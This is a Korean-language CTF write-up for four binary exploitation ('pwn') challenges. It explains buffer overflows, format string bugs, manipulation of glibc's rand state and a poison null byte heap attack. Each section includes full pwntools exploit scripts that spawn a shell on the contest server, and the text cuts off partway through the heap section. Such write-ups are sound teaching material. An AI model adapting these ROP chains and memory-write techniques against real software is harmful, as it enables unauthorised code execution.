# pwn/Devil's Convergence

### Challenge

PIE(X), NX(O), stack canary(X)

프로그램은 `Control`, `War`, `Bomb` 세 함수를 순서대로 호출하며, 세 함수는 전역 변수 `contract_seal`을 공유한다.

```c
uint64_t contract_seal;

void initialize(void)
{
    contract_seal = (uint64_t)system;
}

void control_manipulation(void)
{
    char input[4];
    char output[4];

    read(0, input, 4);
    for (int i = 0; i < 4; i++)
        output[i] = input[i] ^ ((uint8_t *)&contract_seal)[i];
    write(1, output, 4);
}

void war_devils_prophecy(void)
{
    char input[4];
    char output[4];

    read(0, input, 4);
    for (int i = 0; i < 4; i++)
        output[i] = input[i] ^ ((uint8_t *)&contract_seal)[i + 4];
    write(1, output, 4);
}
```

control_manipulation, war_devils_prophecy 두 함수는 각각 `system` 주소의 하위 4바이트와 상위 4바이트를 XOR한다. 이때 각 입력으로 `\x00` 4 바이트를 주면 출력이 XOR 결과가 곧 원본 바이트가 되므로 `system` 주소를 구할 수 있고, libc base도 계산할 수 있다.

마지막 함수에는 `0x200`바이트를 스택 버퍼로 복사하는 stack buffer overflow가 있다.

```c
void bomb_devils_contract(void)
{
    char stack_buffer[0x4c];
    int i;
    uint8_t *heap_buffer;

    heap_buffer = malloc(0x200);
    if (!heap_buffer)
        exit(1);

    read(0, heap_buffer, 0x200);

    for (i = 0; i < 0x200; i++)
        heap_buffer[i] ^= ((uint8_t *)&contract_seal)[i % 8];

    memcpy(stack_buffer, heap_buffer, 0x200);
    free(heap_buffer);
}
```

`stack_buffer` 자체는 `0x4c`바이트지만 컴파일된 바이너리에서는 `rbp-0x50`에 배치된다. 따라서 버퍼 시작점부터 저장된 반환 주소까지의 오프셋은 `0x58`이다.

입력은 스택으로 복사되기 전에 `system` 포인터의 8바이트 표현을 마스크로 사용해 XOR된다. 원하는 스택 바이트열을 $D$라고 하면 실제로 보내야 하는 바이트열은 다음과 같다.

```math
P[i] = D[i] \oplus \texttt{contract\_seal}[i \bmod 8]
```

앞에서 `system`의 실제 주소를 복구했으므로, `ret`, `pop rdi; ret`, `"/bin/sh"`, `system`으로 이루어진 ret2libc ROP 체인을 구성한다. 마지막으로 체인 전체를 동일한 8바이트 마스크로 XOR해 전송하면, XOR가 한 번 더 적용되는 과정에서 원래의 ROP 체인이 복원되어 스택에 기록된다.

### Solve

```python
from pwn import *

libc = ELF("./libc.so.6")
p = remote("remote.infoseciitr.in", 8005)

p.sendafter(b"control: ", b"\x00" * 4)
p.recvuntil(b"essence: ")
system_low = u32(p.recv(4))

p.sendafter(b"War: ", b"\x00" * 4)
p.recvuntil(b"essence: ")
system_high = u32(p.recv(4))

system = system_low | (system_high << 32)
libc.address = system - libc.sym["system"]

ret = libc.address + 0x2882F
pop_rdi = libc.address + 0x10F78B
bin_sh = next(libc.search(b"/bin/sh\x00"))

payload = b"A" * 0x58
payload += p64(ret)
payload += p64(pop_rdi)
payload += p64(bin_sh)
payload += p64(system)
payload = payload.ljust(0x200, b"\x00")

key = p64(system)
encoded = bytes(
    payload[index] ^ key[index % 8]
    for index in range(len(payload))
)

p.sendafter(b"contract: ", encoded)
p.interactive()
```

---

# pwn/Aladdin ka Chirag

### Challenge

Full RELRO(O), PIE(O), NX(O), stack canary(X)

모든 입력은 `cave`에서 처리된다.

```c
void cave(void)
{
    char wish[8];
    char name[8];

    printf("Enter your name >> ");
    read(0, name, 0x12);
    printf("okay %s you can grant a small wish now!", name);

    printf("Enter your wish >> ");
    read(0, wish, 8);
    printf(wish);
}
```

스택 배치는 다음과 같다.

```text
rbp-0x10  wish[8]       
rbp-0x08  name[8]
rbp+0x00  saved rbp
rbp+0x08  saved rip
```

`printf(wish)`로 인해 사용자 입력이 포맷 문자열로 사용된다. 또한 `name`은 크기가 8바이트인 버퍼인데 read는 18바이트 만큼 하니까 저장된 `rbp` 그리고 `rip`의 하위 2바이트까지 덮을 수 있다.

cave의 원래 반환 주소는 `PIE base + 0x13D2`이다. 

```
.text:00000000000013CD                 call    cave
.text:00000000000013D2                 nop
```

saved RIP의 하위 2바이트를 덮으면 PIE base의 ASLR에 의해 결정되는 bits 12–15 까지 함께 변경되어 평균 `1/16`의 brute force가 필요하다.

그러나 이 문제의 목표 주소들은 모두 원래 반환 주소와 같은 상위 바이트(`0x13xx`)를 가지므로, 최하위 1바이트만 덮어도 원하는 위치로 제어 흐름을 변경할 수 있다.

```text
원래 반환 위치       PIE base + 0x13D2
main 재진입 위치     PIE base + 0x13B0
call cave 재실행     PIE base + 0x13CD
cave의 leave; ret    PIE base + 0x13AA
```

4개 주소는 같은 `0x100`바이트 범위에 있다. 따라서 `D2`만 `B0`, `CD`, `AA`로 바꾸면 두 번째 하위 바이트와 PIE base의 ASLR로 인해 랜덤하게 결정되는 하위 16비트(bits 12~15)를 보존한 채 원하는 위치로 이동할 수 있다.

### Solve-1 

첫 번째 방법은 `main+4`인 `push rbp`로 반복해서 돌아가는 방법이다. `

cave의 saved rbp를 원하는 값으로 덮고 rip 하위 1바이트 덮어서 main+4 로 가면 push rbp로 스택에 원하는 값을 저장하고 다시 call cave를 하고 다시 실행된 `main`의 `push rbp`가 이를 스택에 쌓는다.

이를 반복해 ROP 체인을 역순으로 쌓은 뒤 마지막 입력에서는 rip 를 냅둔다 그러면 원래 `main`의  `pop rbp; ret`가 쌓인 체인을 실행한다.

```python
from pwn import *

libc = ELF("./libc.so.6")
p = remote("remote.infoseciitr.in", 8007)

def loop(saved_rbp, wish=b"A" * 8):
    name = b"A" * 8 + p64(saved_rbp) + b"\xB0"
    p.sendafter(b"name >> ", name)
    p.sendafter(b"wish >> ", wish)

loop(0, b"%11$llx\x00")
libc_return = int(p.recvline(), 16)
libc.address = libc_return - 0x2A1CA

system = libc.sym["system"]
pop_rdi = libc.address + 0x10F78B
pop_rsi = libc.address + 0x110A7D
bin_sh = next(libc.search(b"/bin/sh\x00"))

for value in [system, bin_sh, pop_rdi, 0]:
    loop(value)

p.sendafter(b"name >> ", b"A")
p.sendafter(b"wish >> ", b"A")
p.interactive()
```

### Solve-2

두 번째 방법은 `call cave` 자체를 반복하는 방법이다. 

`printf`에는 `wish`의 시작 주소가 전달된다. 하지만 C 문자열에는 길이 정보가 없고, `printf`는 `\x00`을 만날 때까지 주소를 계속 증가시키며 읽는다.

이때 `wish[8]`, `name[8]`, saved rbp가 연속되어 있으므로 널 바이트만 없으면 세 영역을 이어 최대 24바이트의 포맷 문자열을 구성할 수 있다. 

```c
void cave(void)
{
    char wish[8];
    char name[8];

	... 
	
    printf(wish);
}
```

뿐만 아니라 `printf(wish)` 포맷 스트링 버그는 `%n` 계열을 이용한 메모리 쓰기에도 사용할 수 있다. 

```
python3 test.py

from pwn import *

context.log_level = "error"

for i in range(1, 21):
    p = process("./chall")

    p.sendafter(
        b"name >> ",
        p64(0x4242424242424242) + p64(0x4141414141414141),
    )
    p.sendafter(b"wish >> ", f"%{i}$p".encode())

    out = p.recvall().decode(errors="ignore").replace("\n", " ")
    print(f"%{i}$p -> {out}")

    p.close()

%1$p -> 0x7fff6f115300 Your wish is being fulfilled! 
%2$p -> 0x8 Your wish is being fulfilled! 
%3$p -> 0x77da5231bb91 Your wish is being fulfilled! 
%4$p -> 0x13 Your wish is being fulfilled! 
%5$p -> (nil) Your wish is being fulfilled! 
%6$p -> 0x70243625 Your wish is being fulfilled! 
%7$p -> 0x4242424242424242 Your wish is being fulfilled! 
%8$p -> 0x4141414141414141 Your wish is being fulfilled! 
%9$p -> 0x5667c63303d2 Your wish is being fulfilled! 
%10$p -> 0x7ffe25f452e0 Your wish is being fulfilled! 
%11$p -> 0x71a38a42a1ca Your wish is being fulfilled! 
%12$p -> 0x7ffd055af0b0 Your wish is being fulfilled! 
%13$p -> 0x7ffc0e7c1f08 Your wish is being fulfilled! 
%14$p -> 0x1a7b7d040 Your wish is being fulfilled! 
%15$p -> 0x582fce6ee3ac Your wish is being fulfilled! 
%16$p -> 0x7fffa9693458 Your wish is being fulfilled! 
%17$p -> 0xd04f44cf5211c92d Your wish is being fulfilled! 
%18$p -> 0x1 Your wish is being fulfilled! 
%19$p -> (nil) Your wish is being fulfilled! 
%20$p -> 0x5b05ebcb5d98 Your wish is being fulfilled! 
```

특히 이 바이너리에서는 `%8$p`가 saved `rbp` 슬롯의 값을 참조한다. 따라서 해당 슬롯에  타겟 주소를 넣으면 `%8$hn`으로 그 주소에 원하는 값을 2바이트씩 기록할 수 있다.

이를 이용해 BSS 영역에 ROP 체인을 2바이트씩 작성한다. 체인을 모두 구성한 뒤 saved `rbp`를 `BSS-8`로 덮고 `cave`의 `leave; ret`를 실행하면 `leave`의 `mov rsp, rbp`에 의해 `rsp`가 BSS로 이동한다. 이후 `ret`은 BSS에 작성한 ROP 체인을 새로운 스택으로 사용하며 실행을 이어간다. (stack pivot)

```python
from pwn import *

libc = ELF("./libc.so.6")
p = remote("remote.infoseciitr.in", 8007)

def format_round(format_string):
    payload = format_string.ljust(0x18, b"\x00")
    p.sendafter(b"name >> ", payload[8:] + b"\xCD")
    p.sendafter(b"wish >> ", payload[:8])

def write_qword(address, value):
    for offset in range(0, 8, 2):
        halfword = u16(p64(value)[offset : offset + 2])
        if halfword == 0:
            directive = b"%8$hn"
        else:
            directive = f"%{halfword}c%8$hn".encode()

        payload = directive.ljust(0x10, b"\x00")
        payload += p64(address + offset)
        format_round(payload)

format_round(b"%11$p")
libc.address = int(p.recvline(), 16) - 0x2A1CA

format_round(b"%9$p")
binary.address = int(p.recvline(), 16) - 0x13CD

pivot_stack = binary.bss() + 0xC00
pop_rdi = libc.address + 0x10F78B
bin_sh = next(libc.search(b"/bin/sh\x00"))
system = libc.sym["system"]

write_qword(pivot_stack, pop_rdi)
write_qword(pivot_stack + 8, bin_sh)
write_qword(pivot_stack + 0x10, system)

name = p64(0) + p64(pivot_stack - 8) + b"\xAA"
p.sendafter(b"name >> ", name)
p.sendafter(b"wish >> ", p64(0))
p.interactive()
```

---

# pwn/Gamble

### Challenge

Full RELRO(O), PIE(O), NX(O), stack canary(O) 

```
int menu()
{
  puts("\n--- Main Menu ---");
  puts("[1] Login");
  puts("[2] Place Bet");
  puts("[3] Gamble");
  puts("[4] Exit");
  return printf("> ");
}
```

login, bet, gamble, exit 기능이 있는 프로그램이다 

```c
int menu(void)
{
    puts("\n--- Main Menu ---");
    puts("[1] Login");
    puts("[2] Place Bet");
    puts("[3] Gamble");
    puts("[4] Exit");
    return printf("> ");
}
```

`gamble()`에서는 `rand()`의 반환값으로 초기 값을 만든다. 이 값이 `0xFFE` 이하이면 `win()`을 호출해 플래그를 출력한다.

```c
void gamble(void)
{
    unsigned int user_id;
    uint64_t value;
    const char *messages[5] = {
        "Luck issue.",
        "...",
        "Exception thrown: HorribleFateError.",
        "Debug your brain and try again.",
        "..."
    };

    printf("Enter your user ID to gamble: ");
    scanf("%u", &user_id);
    getchar();

    if (user_id >= 10) {
        puts("Invalid user ID!");
        return;
    }

    if (!users[user_id].has_bet) {
        puts("Please place a bet before gambling!");
        return;
    }

    puts("Let's go gambling!");
    puts("You have 5 chances. Good luck!");

    value = rand() % 0xFFFFFFFFFFFFF000ULL;

    for (int i = 0; i < 5; i++) {
        puts("Press ENTER to gamble...");
        getchar();

        if (value <= 0xFFE) {
            puts("Congratulations! You guessed it right!");
            win();
            exit(0);
        }

        value = value * (i + 1) + 1337;

        puts("Awwwww... Dangit!!!!!!!\n");
        puts(messages[i]);
    }

    puts("Sorry, you've used all your chances.");
    puts("I'm gonna take all your money including your wallet amount!");

    *users[user_id].wallet = 0;
}
```

다음으로 `login()`을 보면 사용자가 입력한 코인 수를 wallet 포인터에 더한다.

```c
void login(void)
{
    unsigned int user_id;
    int64_t coins;

    printf("Enter your user ID (0-9): ");
    scanf("%u", &user_id);
    getchar();

    if (user_id >= 10) {
        puts("Invalid user ID!");
        exit(1);
    }

    if (!users[user_id].need_login) {
        printf(
            "Welcome back, %s! Current balance: %lld coins\n",
            users[user_id].name,
            users[user_id].wallet
        );
        return;
    }

    printf("Welcome new user! Please enter your name: ");
    fgets(users[user_id].name, sizeof(users[user_id].name), stdin);
    users[user_id].name[strcspn(users[user_id].name, "\n")] = '\0';

    printf("Hello, %s\n", users[user_id].name);
    printf("Enter amount of coins you want: ");

    if (scanf("%lld", &coins) != 1) {
        puts("ERROR: Invalid amount");

        int ch;
        do {
            ch = getchar();
        } while (ch != '\n' && ch != EOF);

        return;
    }

    getchar();

    users[user_id].wallet += coins;
    users[user_id].need_login = 0;

    printf("Account created! Balance: %lld coins\n", coins);
}
```

`init_users()`에서는 전역 배열의 사용자 객체를 초기화한다.

```c
void init_users(void)
{
    for (int i = 0; i < 10; i++) {
        memset(users[i].name, 0, sizeof(users[i].name));
        users[i].wallet = NULL;
        users[i].need_login = 1;
        users[i].has_bet = 0;
    }
}

struct User {
    char name[0x40];
    uint64_t *wallet;
    uint8_t need_login;
    uint8_t has_bet;
    uint8_t padding[6];
};

struct User users[10];
```

전역 배열에는 사용자 10명이 저장되며, 각 객체의 크기는 `0x50`이다.

문제는 `wallet`이 단순히 코인 수를 저장하는 정수가 아니라 `uint64_t *` 포인터라는 점이다. 따라서 이 코드는 잔액을 증가시키는 것이 아니라 포인터를 `coins * 8`바이트만큼 이동시킨다.

```c
users[id].wallet += coins;
```

초기값이 NULL이므로 새 사용자를 등록한 뒤 `wallet`은 다음 주소를 갖는다.

```c
users[id].wallet = (uint64_t *)(coins * 8);
```

즉 입력한 `coins` 값으로 `wallet`을 원하는 주소에 맞출 수 있다. 이후 `wallet`의 사용 지점을 따라가면 `gamble()`에서 다음 코드를 확인할 수 있다.

```c
*users[id].wallet = 0;
```

즉 8바이트 정렬된 주소 `A`에 8바이트 0을 쓰려면 코인 수를 다음과 같이 정하면 된다.

$$  
\texttt{coins} = \frac{A}{8}  
$$

다음으로 `bet()`의 스택 프레임을 보면 10바이트 `amount` 배열 바로 뒤에 `printf()`의 format 문자열이 놓여 있다. 

```
rbp-0xa5  ch
rbp-0xa4  user_id
rbp-0xa0  i
rbp-0x9a  amount[10]
rbp-0x90  format
```

```c
void bet(void)
{
    unsigned int user_id;
    char amount[10];
    char message[128] =
        "Rupees or $Dollars doesn't matter! You are gonna lose it all!\n";

    printf("Plese enter id to place bet: ");
    scanf("%u", &user_id);
    getchar();

    if (user_id >= 10) {
        puts("Invalid user ID!");
        return;
    }

    if (users[user_id].has_bet) {
        puts("Bet already placed for this session!");
        return;
    }

    if (users[user_id].need_login) {
        puts("You need to login first before placing a bet!");
        return;
    }

    users[user_id].has_bet = 1;
    memset(amount, 0, sizeof(amount));

    printf("Enter your bet amount (Please specify Currency): ");

    for (int i = 0; i < 16; i++) {
        int ch = getchar();

        if (ch == '\n')
            break;

        amount[i] = ch;
    }

    printf(message);
}
```

`amount`의 크기는 10바이트지만 입력 루프는 최대 16바이트를 저장한다. 따라서 처음 10바이트는 `amount`에 들어가고, 나머지 6바이트는 바로 뒤에 있는 `message`의 앞부분을 변경한다.

```
amount[0:10]   입력의 앞 10바이트
message[0:6]   입력의 뒤 6바이트
```

이후 프로그램은 변경된 `message`를 그대로 format 문자열로 사용한다.

```
printf(message);
```

먼저 libc 주소를 leak할 수 있는 포맷 인자를 찾기 위해 `%1$p`부터 순서대로 출력해 확인했다.

```python 
from pwn import *
import re

context.log_level = "error"

libc = ELF("./libc.so.6", checksec=False)

for i in range(1, 31):
    p = process("./chal")

    libc.address = p.libs()[libc.path]

    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"(0-9): ", b"0")
    p.sendlineafter(b"name: ", b"leaker")
    p.sendlineafter(b"want: ", b"1")

    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"bet: ", b"0")
    p.sendlineafter(
        b"Currency): ",
        b"A" * 10 + f"%{i}$p".encode(),
    )

    match = re.search(rb"0x[0-9a-f]+|\(nil\)", p.recvline())

    if not match or match.group() == b"(nil)":
        print(f"%{i}$p -> nil")
    else:
        leak = int(match.group(), 16)
        mark = " <== stdin" if leak == libc.sym["_IO_2_1_stdin_"] else ""
        print(f"%{i}$p -> {leak:#x}{mark}")

    p.close()
    
    
# %19$p -> 0x7b01e30038e0 <== _IO_2_1_stdin_
```

그 결과 `%19$p`에서 libc의 `_IO_2_1_stdin_` 주소가 출력되는 것을 확인했다. 따라서 다음 입력으로 `message`를 `%19$p`로 시작하게 만들면 libc 주소를 leak할 수 있엇다 

```python 
b"A" * 10 + b"%19$p "
```

다음으로 포맷 스트링 버그를 write primitive로 사용하려면, 공격자가 넣은 타겟 주소가 몇 번째 포맷 인자로 해석되는지 확인해야 한다.

`amount`는 10바이트인데, 포인터 하나는 8바이트다. 따라서 앞에 2바이트를 비워 두고 그 뒤에 목표 주소를 넣으면 `amount` 안에 주소 8바이트가 정확히 들어간다. 

```
amount[0:2]   padding
amount[2:10]  target 주소
message[0:]   format 문자열
```

이것도 마찬가지로 마커 값을 넣고 `%n$p`를 순서대로  확인해 보면, `amount[2:10]`에 넣은 값이 `%9$p`에서 출력된다. 따라서 9번째 인자가 우리가 넣은 `target`이라는 뜻이다.

따라서 `%9$p`를 `%9$n`으로 바꾸면 같은 값을 포인터로 해석해 해당 주소에 출력 문자 수를 기록할 수 있다.

```python
b"\x00\x00" + p64(target) + b"%9$n"
```

그 결과 `printf()`가 지금까지 출력한 문자 수가 `target` 주소에 기록된다. 이 시점에는 출력한 문자가 없으므로 `target`에 4바이트 0이 기록된다.

앞서 확인한 승리 조건은 `rand()`에서 시작한 값이 `0xFFE` 이하가 되는 것이다.

실제 glibc의 난수 생성 구현을 더 찾아 보면

```sh
# https://github.com/bminor/glibc/blob/glibc-2.39/stdlib/random_r.c
rand()
  └─ __random()
       └─ __random_r(&unsafe_state, &result)
```

`fptr`와 `rptr`가 가리키는 두 상태값을 더해 다음 상태와 반환값을 만든다.

```c
int32_t *fptr = buf->fptr;
int32_t *rptr = buf->rptr;
uint32_t val;

val = *fptr += (uint32_t) *rptr;

/* Chucking least random bit. */
*result = val >> 1;
```

이후 두 포인터를 상태 테이블의 다음 원소로 이동시킨다.

```c
++fptr;

if (fptr >= end_ptr) {
    fptr = state;
    ++rptr;
} else {
    ++rptr;

    if (rptr >= end_ptr)
        rptr = state;
}

buf->fptr = fptr;
buf->rptr = rptr;
```

따라서 `fptr`와 `rptr`가 가리키는 상태값을 모두 0으로 만들면 다음 난수는 0이 된다.

```
0 + 0 = 0
0 >> 1 = 0
```

어느 상태값을 0으로 만들어야 하는지는 glibc의 초기 상태 설정에서 확인할 수 있다. `random.c`에서는 `fptr`와 `rptr`가 일정한 간격을 유지한 채 상태 테이블을 순환한다고 설명한다.

```
/* FPTR and RPTR are two pointers into the state info, a front and a rear
   pointer. These two pointers are always rand_sep places apart, as they
   cycle through the state information. */
```

기본 상태의 포인터는 다음과 같이 설정된다.

```c
.fptr = &randtbl[SEP_3 + 1],
.rptr = &randtbl[1],
```

`SEP_3`은 3이며, 실제 상태 배열은 `randtbl[1]`부터 시작한다.

```c
randtbl[1] = state[0]
randtbl[2] = state[1]
randtbl[3] = state[2]
randtbl[4] = state[3]
```

따라서 초기 포인터는 다음 상태값을 가리킨다.

```c
rptr = &randtbl[1] = &state[0]
fptr = &randtbl[4] = &state[3]
```

`__srandom_r()`에서도 초기 포인터를 같은 위치에 설정한다.

```c
buf->fptr = &state[buf->rand_sep];
buf->rptr = &state[0];
```

기본 RNG 타입의 `rand_sep`은 3이므로 `srand()`의 초기화가 끝난 뒤에도 각각 `state[3]`과 `state[0]`에서 시작한다.

또 glibc 소스에는 현재 두 상태값을 더한 뒤 두 포인터를 다음 위치로 전진시킨다고 명시되어 있다.

```
/* The basic operation is to add the number at the rear pointer into
   the one at the front pointer. Then both pointers are advanced to
   the next location cyclically in the table. */
```

따라서 호출별로 사용하는 상태값은 다음과 같다.

```c
첫 번째 rand(): state[3] + state[0]
두 번째 rand(): state[4] + state[1]
세 번째 rand(): state[5] + state[2]
```

한 번의 `gamble()`에서는 화면상 다섯 번 시도하지만, `rand()`는 함수 진입 시 한 번만 호출된다.

```c
value = rand();

for (int i = 0; i < 5; i++) {
    ...
}
```

반복문 안에서는 처음 생성한 값을 수식으로 갱신할 뿐 `rand()`를 다시 호출하지 않는다. 따라서 `fptr`와 `rptr`는 베팅 시도마다가 아니라 `gamble()`을 호출할 때마다 한 칸씩 전진한다.

챌린지의 libc에서 `randtbl`은 `libc base + 0x203020`에 있다. 실제 상태 배열은 `randtbl[1]`부터 시작하므로 각 주소는 다음과 같다.

```c
state[0] = libc base + 0x203024
state[1] = libc base + 0x203028
state[2] = libc base + 0x20302c
state[3] = libc base + 0x203030
state[4] = libc base + 0x203034
state[5] = libc base + 0x203038
```

`randtbl`의 상태값을 0으로 만드는 방법은 두 가지다.

1. 포맷 스트링의 `%n`으로 현재 `fptr`와 `rptr`가 사용할 상태값에 4바이트씩 0을 기록한다.
2. `wallet`을 목표 주소로 설정한 뒤, `gamble()`에서 다섯 번 모두 실패하여 함수 마지막의 8바이트 0 write를 실행한다.

### Solve-1(Format String Bug)

첫 번째 방법은 다음 호출에서 바로 사용하는 `state[3]`과 `state[0]`을 각각 0으로 만들면 된다.

```
state[3] = 0
state[0] = 0

첫 번째 rand():
0 + 0 = 0
```

```python
from pwn import *

p = remote("remote.infoseciitr.in", 8004)

STDIN_OFFSET = 0x2038E0
RANDTBL_OFFSET = 0x203020


def login(user_id, name, coins):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"(0-9): ", str(user_id).encode())
    p.sendlineafter(b"name: ", name)
    p.sendlineafter(b"want: ", str(coins).encode())


def bet(user_id, payload):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"bet: ", str(user_id).encode())
    p.sendlineafter(b"Currency): ", payload)


def gamble(user_id):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"gamble: ", str(user_id).encode())
    p.sendlineafter(b"gamble...", b"")


login(0, b"leaker", 1)
bet(0, b"A" * 10 + b"%19$p ")

stdin = int(p.recvline().split()[0], 16)
libc_base = stdin - STDIN_OFFSET

state0 = libc_base + RANDTBL_OFFSET + 0x04
state3 = libc_base + RANDTBL_OFFSET + 0x10

for user_id, target in enumerate([state0, state3], 1):
    login(user_id, b"writer", 1)
    bet(user_id, b"\x00\x00" + p64(target) + b"%9$n")

gamble(1)
p.interactive()
```

### Solve-2(Arbitrary 0 Write)

두 번째 방법은 `*users[id].wallet = 0;`  이게 rand() 호출보다 뒤에서 실행된다는 점을 고려해야 한다.

```c
value = rand();

for (int i = 0; i < 5; i++) {
    ... /* 5번 시도 */*
}

*users[id].wallet = 0;
```

즉 현재 호출의 난수는 이미 생성된 뒤이므로, `wallet`으로는 이후 호출에서 사용할 상태값을 미리 0으로 만들어야 한다. 또한 `wallet`은 `uint64_t *`이므로 한 번에 연속된 두 개의 `int32_t` 상태값을 0으로 만든다.

첫 번째 `gamble()`이 끝날 때 `state[5]`와 `state[6]`을 0으로 만들고, 두 번째 `gamble()`이 끝날 때 `state[1]`과 `state[2]`를 0으로 만든다.

```c
첫 번째 종료:
state[5] = 0
state[6] = 0

두 번째 종료:
state[1] = 0
state[2] = 0
```

그러면 세 번째 `rand()`에서 사용하는 두 값은 다음과 같다.

```c
fptr -> state[5] = 0
rptr -> state[2] = 0
```

따라서 세 번째 `gamble()`에서는 바로 `rand()`가 0을 반환하고 승리 조건을 만족한다.

```python
from pwn import *

p = remote("remote.infoseciitr.in", 8004)

STDIN_OFFSET = 0x2038E0
RAND_TABLE_OFFSET = 0x203020


def login(user_id, name, coins):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"(0-9): ", str(user_id).encode())
    p.sendlineafter(b"name: ", name)
    p.sendlineafter(b"want: ", str(coins).encode())


def bet(user_id, amount):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"bet: ", str(user_id).encode())
    p.sendlineafter(b"Currency): ", amount)


def lose_five_times(user_id):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"gamble: ", str(user_id).encode())

    for _ in range(5):
        p.sendlineafter(b"gamble...", b"")


def gamble_once(user_id):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"gamble: ", str(user_id).encode())
    p.sendlineafter(b"gamble...", b"")


login(0, b"leaker", 1)
bet(0, b"A" * 10 + b"%19$p ")

stdin = int(p.recvline().split()[0], 16)
libc_base = stdin - STDIN_OFFSET

targets = [
    libc_base + RAND_TABLE_OFFSET + 0x18,
    libc_base + RAND_TABLE_OFFSET + 0x08,
]

for user_id, target in enumerate(targets, start=1):
    login(user_id, b"writer", target // 8)
    bet(user_id, b"1")
    lose_five_times(user_id)

login(3, b"winner", 1)
bet(3, b"1")
gamble_once(3)

p.interactive()
```

---

# pwn/Santa's Workshop

### Challenge

Full RELRO(O), PIE(O), NX(O), stack canary(O), glibc 2.35

프로그램에는 gift 할당, 수정, 출력, 해제와 secret 검증 기능이 잇다.

```c
int main(void)
{
    initialize();
    print_banner();
    print_heap_hint();

    while (1) {
        menu();
        scanf("%d", &choice);

        switch (choice) {
        case 1: prepare_gift(); break;
        case 2: rewrite_card(); break;
        case 3: check_gift(); break;
        case 4: deliver_gift(); break;
        case 5: master_key(); break;
        case 6: load_list(); break;
        case 7:
            puts("Merry Christmas and Happy Hacking!");
            exit(0);
        default:
            puts("That's not on Santa's list!");
        }
    }
}
```

`load_list()`는 `/dev/urandom`에서 16바이트를 읽어 전역 변수 `secret`에 저장한 뒤, 같은 값을 새로 할당한 `0x20` 청크에도 복사한다.

IDA에서 확인되는 지역 변수와 전역 변수는 다음과 같다.

```text
rbp-0x0C  fd             /dev/urandom의 file descriptor
rbp-0x08  copy           malloc(0x20)의 반환 ptr

.bss+0x4060  manifest_loaded   Load List 호출 여부 플래그
.bss+0x4080  secret[0:8]       secret의 앞 8바이트
.bss+0x4088  secret[8:16]      secret의 뒤 8바이트
```

```c
int manifest_loaded;
uint8_t secret[0x10];

int load_list(void)
{
    if (manifest_loaded)
        return puts("Secret manifest already loaded into the workshop!");

    int fd = open("/dev/urandom", 0);
    read(fd, secret, 0x10);
    close(fd);
    manifest_loaded = 1;

    puts("Secret manifest loaded into the workshop!");

    void *copy = malloc(0x20);
    memcpy(copy, secret, 0x10);
}
```

`master_key()`는 입력한 16바이트를 전역 `secret`과 비교하고, 두 값이 같으면 플래그를 출력한다.

```c
void master_key(void)
{
    uint8_t input[0x10];

    if (!manifest_loaded) {
        puts("Santa's Workshop is CLOSED! Load the secret first!");
        return;
    }

    printf("Enter Santa's Secret Code: ");
    read(0, input, 0x10);

    if (memcmp(input, secret, 0x10) != 0) {
        puts("Wrong! You're going on the naughty list!");
        exit(0);
    }

    print_flag();
}

void print_flag(void)
{
    char flag[0x68];
    FILE *stream = fopen("flag.txt", "r");

    if (stream) {
        fgets(flag, 100, stream);
        puts(flag);
    } else {
        puts("Error while loading flag.txt contact the author");
    }
}
```

따라서 플래그 출력 조건은 다음과 같다.

```text
manifest_loaded != 0
memcmp(input, secret, 0x10) == 0
```

즉, 힙에 복사된 secret을 릭해서 master key에 그대로 입력하면 플래그를 얻을 수 있다. 

프로그램은 최대 16개의 gift를 관리하고, 청크 포인터와 사용자가 요청한 크기를 전역 배열에 따로 저장한다.

```c
void *gifts[16];
size_t gift_sizes[16];

void prepare_gift(void)
{
    int slot;
    size_t size;

    printf("Gift Slot: ");
    scanf("%d", &slot);

    if (slot < 0 || slot > 15) {
        puts("That shelf doesn't exist!");
        return;
    }

    if (gifts[slot]) {
        puts("There's already a gift in this slot!");
        return;
    }

    printf("Gift Size: ");
    scanf("%lu", &size);

    if (size < 0x50 || size > 0x1000) {
        puts("That size won't fit in Santa's sleigh!");
        return;
    }

    gifts[slot] = malloc(size);
    gift_sizes[slot] = size;
}
```

`rewrite_card()`는 최대 `gift_sizes[slot]`바이트를 입력받은 뒤, `read()`가 반환한 위치에 널 바이트를 추가한다.

```c
void rewrite_card(void)
{
    int slot;

    printf("Gift Slot: ");
    scanf("%d", &slot);

    if (slot < 0 || slot > 15 || !gifts[slot]) {
        puts("No gift in this slot!");
        return;
    }

    printf("Card Message: ");
    ssize_t length = read(0, gifts[slot], gift_sizes[slot]);
    ((char *)gifts[slot])[length] = '\0';
}

```

입력을 요청한 크기만큼 정확히 채우면 할당된 영역의 끝에 널 바이트 하나가 추가로 기록된다. 만약 `0x58`, `0x108`처럼 요청 크기와 usable size가 같은 크기를 사용하면 이 한 바이트가 다음 청크의 `size` 필드 하위 바이트까지 넘어간다.

`size`의 하위 비트에는 `PREV_INUSE` 플래그가 포함되어 있으므로, 널 바이트로 하위 바이트를 0으로 만들면 다음 청크의 크기 정보와 `PREV_INUSE` 비트를 함께 변조할 수 있다.

프로그램은 시작할 때 `malloc(0x10)`으로 얻은 주소를 출력하고 바로 해제한다.

```c
void print_heap_hint(void)
{
    void *chunk = malloc(0x10);
    printf("Ho...Ho...Ho..%p", chunk);
    free(chunk);
}
```

따라서 초기 heap 주소를 얻을 수 있으며, 이를 기준으로 이후 청크들의 위치를 계산할 수 있다.

문제는 두 방식으로 풀 수 있다.

1. poison null byte로 overlapping chunk를 만든 뒤, 겹친 청크를 통해 `load_list()`가 힙에 복사한 secret 16바이트를 릭하기 
2. 같은 취약점으로 libc leak 이후 tcache poisoning과 FSOP까지 연결하기 

### Solve-1

먼저 다음 크기의 gift 세 개를 순서대로 할당한다.

```python
allocate(0, 0x58)
allocate(1, 0x4F8)
allocate(2, 0x50)
```

목표는 `gift[1]`을 해제할 때, 그 앞에 있는 `gift[0]` 내부의 가짜 청크까지 함께 해제된 것처럼 만드는 것이다.

#### glibc 청크 구조

glibc는 `malloc()`으로 할당한 공간 앞에 청크 정보를 저장한다.

```c
struct malloc_chunk {
